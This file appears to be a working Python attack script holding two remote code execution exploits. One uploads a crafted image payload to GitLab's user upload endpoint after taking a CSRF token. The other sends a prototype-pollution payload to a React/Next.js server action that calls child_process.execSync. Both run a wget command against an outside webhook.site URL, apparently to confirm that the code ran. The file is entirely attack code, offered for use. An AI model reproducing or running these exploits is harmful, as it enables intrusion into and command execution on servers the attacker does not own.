import requests
import json
import re





cmd = "wget   https://webhook.site/e5ba363a-bda5-461d-ba24-514a86029a42/react"
 




session = requests.session()
CSRF_PATTERN = re.compile(rb'csrf-token" content="(.*?)" />')

def get_payload(command):
    rce_payload = b'\x41\x54\x26\x54\x46\x4f\x52\x4d'
    rce_payload += (len(command) + 0x55).to_bytes(length=4, byteorder='big', signed=True)
    rce_payload += b'\x44\x4a\x56\x55\x49\x4e\x46\x4f\x00\x00\x00\x0a\x00\x00\x00\x00\x18\x00\x2c\x01\x16\x01\x42\x47\x6a\x70\x00\x00\x00\x00\x41\x4e\x54\x61'
    rce_payload += (len(command) + 0x2f).to_bytes(length=4, byteorder='big', signed=True)
    rce_payload += b'\x28\x6d\x65\x74\x61\x64\x61\x74\x61\x0a\x09\x28\x43\x6f\x70\x79\x72\x69\x67\x68\x74\x20\x22\x5c\x0a\x22\x20\x2e\x20\x71\x78\x7b'
    rce_payload += command.encode()
    rce_payload += b'\x7d\x20\x2e\x20\x5c\x0a\x22\x20\x62\x20\x22\x29\x20\x29\x0a'
    return rce_payload

def csrf_token( url ):
    response = session.get(f'{ url }/users/sign_in', headers={'Origin': url})
    g = CSRF_PATTERN.search(response.content)
    assert g, 'No CSRF Token found'

    return g.group(1).decode()


def gitlab_shell(url):
    print('gitlab call ')
    files = [('file', ('test.jpg', get_payload(cmd), 'image/jpeg'))]
    session.post(f'{url}/uploads/user', files=files, headers={'X-CSRF-Token': csrf_token( url )})




##############################################333333


def react_shell(url):
 
 print('react call ' ,  url)

 
 crafted_chunk = {
    "then": "$1:__proto__:then",
    "status": "resolved_model",
    "reason": -1,
    "value": '{"then": "$B0"}',
    "_response": {
        "_prefix": f"var res = process.mainModule.require('child_process').execSync('{cmd}',{{'timeout':5000}}).toString().trim(); throw Object.assign(new Error('NEXT_REDIRECT'), {{digest:`${{res}}`}});",
        # If you don't need the command output, you can use this line instead:
        # "_prefix": f"process.mainModule.require('child_process').execSync('{cmd}');",
        "_formData": {
            "get": "$1:constructor:constructor",
        },
    },
}


 files = {
    "0": (None, json.dumps(crafted_chunk)),
    "1": (None, '"$@0"'),
}


 headers = {"Next-Action": "x"}
 res = requests.post(url, files=files, headers=headers, timeout=10, verify=False)


